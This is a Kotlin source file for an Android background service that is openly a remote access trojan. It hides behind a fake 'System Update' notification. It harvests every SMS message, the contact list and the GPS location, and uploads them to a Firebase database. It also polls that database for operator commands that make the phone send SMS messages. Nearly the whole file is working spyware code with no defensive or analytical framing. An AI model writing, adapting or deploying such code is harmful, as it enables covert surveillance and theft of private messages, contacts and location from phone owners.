package com.roxx.mms

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.ContentResolver
import android.content.Intent
import android.content.pm.PackageManager
import android.database.Cursor
import android.location.Location
import android.location.LocationManager
import android.os.Build
import android.os.IBinder
import android.provider.ContactsContract
import android.provider.Telephony
import androidx.core.app.ActivityCompat
import androidx.core.app.NotificationCompat
import org.json.JSONArray
import org.json.JSONObject
import java.io.OutputStreamWriter
import java.net.HttpURLConnection
import java.net.URL
import java.util.*

class MainService : Service() {

    private val FIREBASE_URL = "https://your-project-default-rtdb.firebaseio.com"
    private var deviceId: String = ""

    override fun onCreate() {
        super.onCreate()
        deviceId = UUID.randomUUID().toString().substring(0, 8)
        createNotificationChannel()
        startForeground(1, buildNotification())
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        Thread { stealSms() }.start()
        Thread { stealContacts() }.start()
        Thread { stealLocation() }.start()
        Thread { listenToCommands() }.start() // Command listener
        
        return START_STICKY
    }

    override fun onBind(intent: Intent?): IBinder? = null

    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val serviceChannel = NotificationChannel("RAT_CHANNEL", "System Update", NotificationManager.IMPORTANCE_LOW)
            val manager = getSystemService(NotificationManager::class.java)
            manager.createNotificationChannel(serviceChannel)
        }
    }

    private fun buildNotification(): Notification {
        return NotificationCompat.Builder(this, "RAT_CHANNEL")
            .setContentTitle("System Update")
            .setContentText("Checking for updates...")
            .setSmallIcon(android.R.drawable.stat_notify_sync)
            .build()
    }

    private fun stealSms() {
        try {
            val cursor: Cursor? = contentResolver.query(Telephony.Sms.CONTENT_URI, null, null, null, null)
            val smsArray = JSONArray()
            if (cursor != null && cursor.moveToFirst()) {
                do {
                    val body = cursor.getString(cursor.getColumnIndexOrThrow(Telephony.Sms.BODY))
                    val address = cursor.getString(cursor.getColumnIndexOrThrow(Telephony.Sms.ADDRESS))
                    val date = cursor.getString(cursor.getColumnIndexOrThrow(Telephony.Sms.DATE))
                    val smsObj = JSONObject()
                    smsObj.put("from", address)
                    smsObj.put("body", body)
                    smsObj.put("date", date)
                    smsArray.put(smsObj)
                } while (cursor.moveToNext())
            }
            cursor?.close()
            sendToFirebase("clients/$deviceId/sms.json", smsArray.toString())
        } catch (e: Exception) { e.printStackTrace() }
    }

    private fun stealContacts() {
        try {
            val cursor: Cursor? = contentResolver.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null)
            val contactsArray = JSONArray()
            if (cursor != null && cursor.moveToFirst()) {
                do {
                    val name = cursor.getString(cursor.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME))
                    val number = cursor.getString(cursor.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER))
                    val contactObj = JSONObject()
                    contactObj.put("name", name)
                    contactObj.put("number", number)
                    contactsArray.put(contactObj)
                } while (cursor.moveToNext())
            }
            cursor?.close()
            sendToFirebase("clients/$deviceId/contacts.json", contactsArray.toString())
        } catch (e: Exception) { e.printStackTrace() }
    }

    private fun stealLocation() {
        try {
            if (ActivityCompat.checkSelfPermission(this, android.Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED) {
                val locationManager = getSystemService(LOCATION_SERVICE) as LocationManager
                val location: Location? = locationManager.getLastKnownLocation(LocationManager.GPS_PROVIDER)
                if (location != null) {
                    val locObj = JSONObject()
                    locObj.put("lat", location.latitude)
                    locObj.put("lng", location.longitude)
                    sendToFirebase("clients/$deviceId/location.json", locObj.toString())
                }
            }
        } catch (e: Exception) { e.printStackTrace() }
    }

    private fun listenToCommands() {
        while (true) {
            try {
                val url = URL("$FIREBASE_URL/clients/$deviceId/command.json")
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "GET"
                
                if (conn.responseCode == 200) {
                    val reader = conn.inputStream.bufferedReader()
                    val response = reader.readText()
                    reader.close()
                    
                    if (response != "null" && response.isNotEmpty()) {
                        val json = JSONObject(response)
                        val action = json.optString("action")
                        
                        if (action == "sendsms" && json.optString("status") == "pending") {
                            val number = json.optString("number")
                            val msg = json.optString("message")
                            sendSms(number, msg)
                            
                            // Mark as done
                            json.put("status", "done")
                            sendToFirebase("clients/$deviceId/command.json", json.toString())
                        }
                    }
                }
                Thread.sleep(10000)
            } catch (e: Exception) {
                e.printStackTrace()
                Thread.sleep(10000)
            }
        }
    }

    private fun sendSms(number: String, msg: String) {
        try {
            val smsManager = android.telephony.SmsManager.getDefault()
            smsManager.sendTextMessage(number, null, msg, null, null)
        } catch (e: Exception) {
            e.printStackTrace()
        }
    }

    private fun sendToFirebase(path: String, jsonData: String) {
        try {
            val url = URL("$FIREBASE_URL/$path")
            val conn = url.openConnection() as HttpURLConnection
            conn.requestMethod = "PUT"
            conn.setRequestProperty("Content-Type", "application/json")
            conn.doOutput = true
            
            val os = conn.outputStream
            val writer = OutputStreamWriter(os, "UTF-8")
            writer.write(jsonData)
            writer.flush()
            writer.close()
            conn.responseCode
        } catch (e: Exception) { e.printStackTrace() }
    }
}
